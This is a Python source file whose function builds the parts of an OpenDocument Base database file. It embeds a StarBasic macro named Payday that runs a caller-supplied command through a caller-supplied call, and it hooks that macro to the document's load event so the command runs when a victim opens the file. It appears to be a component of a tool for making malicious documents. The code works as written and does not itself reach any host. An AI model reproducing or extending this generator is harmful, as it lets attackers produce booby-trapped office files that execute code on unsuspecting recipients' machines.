import os
import os.path as osp


def macro_generate(workdir: str, vbacall: str, payload: str):
    basic_dir = osp.join(workdir, "Basic")
    os.mkdir(basic_dir)

    with open(osp.join(basic_dir, "script-lc.xml"), "w") as f:
        f.write("""<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE library:libraries PUBLIC "-//OpenOffice.org//DTD OfficeDocument 1.0//EN" "libraries.dtd">
<library:libraries xmlns:library="http://openoffice.org/2000/library" xmlns:xlink="http://www.w3.org/1999/xlink">
 <library:library library:name="Standard" library:link="false"/>
</library:libraries>""")

    module_subdir = osp.join(basic_dir, "Standard")
    os.mkdir(module_subdir)

    with open(osp.join(module_subdir, "Module1.xml"), "w") as f:
        f.write(f"""<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE script:module PUBLIC "-//OpenOffice.org//DTD OfficeDocument 1.0//EN" "module.dtd">
<script:module xmlns:script="http://openoffice.org/2000/script" script:name="Module1" script:language="StarBasic" script:moduleType="normal">REM  *****  BASIC  *****

Sub Payday
{vbacall}(&quot;{payload}&quot;, 0)
End Sub
</script:module>""")

    with open(osp.join(module_subdir, "script-lb.xml"), "w") as f:
        f.write("""<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE library:library PUBLIC "-//OpenOffice.org//DTD OfficeDocument 1.0//EN" "library.dtd">
<library:library xmlns:library="http://openoffice.org/2000/library" library:name="Standard" library:readonly="false" library:passwordprotected="false">
 <library:element library:name="Module1"/>
</library:library>""")

    ## END of basic

    # Configurations2
    os.mkdir(osp.join(workdir, "Configurations2"))
    # END configurations2

    # Content.xml

    content_xml = """<?xml version="1.0" encoding="UTF-8"?>
<office:document-content xmlns:meta="urn:oasis:names:tc:opendocument:xmlns:meta:1.0" \
xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" \
xmlns:fo="urn:oasis:names:tc:opendocument:xmlns:xsl-fo-compatible:1.0" \
xmlns:ooo="http://openoffice.org/2004/office" xmlns:xlink="http://www.w3.org/1999/xlink" \
xmlns:dc="http://purl.org/dc/elements/1.1/" \
xmlns:style="urn:oasis:names:tc:opendocument:xmlns:style:1.0" \
xmlns:text="urn:oasis:names:tc:opendocument:xmlns:text:1.0" \
xmlns:draw="urn:oasis:names:tc:opendocument:xmlns:drawing:1.0" \
xmlns:dr3d="urn:oasis:names:tc:opendocument:xmlns:dr3d:1.0" \
xmlns:svg="urn:oasis:names:tc:opendocument:xmlns:svg-compatible:1.0" \
xmlns:chart="urn:oasis:names:tc:opendocument:xmlns:chart:1.0" \
xmlns:rpt="http://openoffice.org/2005/report" \
xmlns:table="urn:oasis:names:tc:opendocument:xmlns:table:1.0" \
xmlns:number="urn:oasis:names:tc:opendocument:xmlns:datastyle:1.0" \
xmlns:ooow="http://openoffice.org/2004/writer" \
xmlns:oooc="http://openoffice.org/2004/calc" \
xmlns:of="urn:oasis:names:tc:opendocument:xmlns:of:1.2" \
xmlns:tableooo="http://openoffice.org/2009/table" \
xmlns:calcext="urn:org:documentfoundation:names:experimental:calc:xmlns:calcext:1.0" \
xmlns:drawooo="http://openoffice.org/2010/draw" \
xmlns:loext="urn:org:documentfoundation:names:experimental:office:xmlns:loext:1.0" \
xmlns:field="urn:openoffice:names:experimental:ooo-ms-interop:xmlns:field:1.0" \
xmlns:math="http://www.w3.org/1998/Math/MathML" \
xmlns:form="urn:oasis:names:tc:opendocument:xmlns:form:1.0" \
xmlns:script="urn:oasis:names:tc:opendocument:xmlns:script:1.0" \
xmlns:dom="http://www.w3.org/2001/xml-events" \
xmlns:xforms="http://www.w3.org/2002/xforms" \
xmlns:xsd="http://www.w3.org/2001/XMLSchema" \
xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" \
xmlns:formx="urn:openoffice:names:experimental:ooxml-odf-interop:xmlns:form:1.0" \
xmlns:xhtml="http://www.w3.org/1999/xhtml" \
xmlns:grddl="http://www.w3.org/2003/g/data-view#" \
xmlns:css3t="http://www.w3.org/TR/css3-text/" \
xmlns:db="urn:oasis:names:tc:opendocument:xmlns:database:1.0" office:version="1.3">\
<office:scripts>\
<office:event-listeners>\
<script:event-listener script:language="ooo:script" script:event-name="dom:load" \
xlink:href="vnd.sun.star.script:Standard.Module1.Payday?language=Basic&amp;location=document" \
xlink:type="simple"/>
</office:event-listeners>\
</office:scripts>\
<office:font-face-decls/>\
<office:automatic-styles/>\
<office:body>\
<office:database>\
<db:data-source>\
<db:connection-data>\
<db:connection-resource xlink:href="sdbc:embedded:hsqldb" xlink:type="simple"/>\
<db:login db:is-password-required="false"/>\
</db:connection-data>\
<db:driver-settings db:system-driver-settings="" db:base-dn="" db:parameter-name-substitution="false"/>\
<db:application-connection-settings db:is-table-name-length-limited="false" db:append-table-alias-name="false" db:max-row-count="100">\
<db:table-filter>\
<db:table-include-filter>\
<db:table-filter-pattern>%\
</db:table-filter-pattern>\
</db:table-include-filter>\
</db:table-filter>\
<db:data-source-settings>\
<db:data-source-setting db:data-source-setting-is-list="false" db:data-source-setting-name="Type" db:data-source-setting-type="string">\
<db:data-source-setting-value>simple\
</db:data-source-setting-value>\
</db:data-source-setting>\
</db:data-source-settings>\
</db:application-connection-settings>\
</db:data-source>\
</office:database>\
</office:body>\
</office:document-content>"""

    with open(osp.join(workdir, "content.xml"), "w") as f:
        f.write(content_xml)

    # END content.xml

    for x in ["database", "forms", "META-INF"]:
        os.mkdir(osp.join(workdir, x))

    with open(osp.join(workdir, "META-INF", "manifest.xml"), "w") as f:
        f.write("""\
<?xml version="1.0" encoding="UTF-8"?>
<manifest:manifest xmlns:manifest="urn:oasis:names:tc:opendocument:xmlns:manifest:1.0" manifest:version="1.3" xmlns:loext="urn:org:documentfoundation:names:experimental:office:xmlns:loext:1.0">
 <manifest:file-entry manifest:full-path="/" manifest:version="1.3" manifest:media-type="application/vnd.oasis.opendocument.base"/>
 <manifest:file-entry manifest:full-path="Configurations2/" manifest:media-type="application/vnd.sun.xml.ui.configuration"/>
 <manifest:file-entry manifest:full-path="content.xml" manifest:media-type="text/xml"/>
 <manifest:file-entry manifest:full-path="settings.xml" manifest:media-type="text/xml"/>
 <manifest:file-entry manifest:full-path="Basic/Standard/Module1.xml" manifest:media-type="text/xml"/>
 <manifest:file-entry manifest:full-path="Basic/Standard/script-lb.xml" manifest:media-type="text/xml"/>
 <manifest:file-entry manifest:full-path="Basic/script-lc.xml" manifest:media-type="text/xml"/>
</manifest:manifest>""")

    # END meta-inf
    # Mimetype

    with open(osp.join(workdir, "mimetype"), "w") as f:
        f.write("application/vnd.oasis.opendocument.base")

    # END mimetype

    os.mkdir(osp.join(workdir, "reports"))

    # Settings.xml

    settings_xml = """<?xml version="1.0" encoding="UTF-8"?>
<office:document-settings \
xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" \
xmlns:ooo="http://openoffice.org/2004/office" \
xmlns:xlink="http://www.w3.org/1999/xlink" \
xmlns:number="urn:oasis:names:tc:opendocument:xmlns:datastyle:1.0" \
xmlns:config="urn:oasis:names:tc:opendocument:xmlns:config:1.0" \
xmlns:table="urn:oasis:names:tc:opendocument:xmlns:table:1.0" \
xmlns:svg="http://www.w3.org/2000/svg" \
xmlns:db="urn:oasis:names:tc:opendocument:xmlns:database:1.0" office:version="1.3"/>"""

    with open(osp.join(workdir, "settings.xml"), "w") as f:
        f.write(settings_xml)

    # END settings.xml
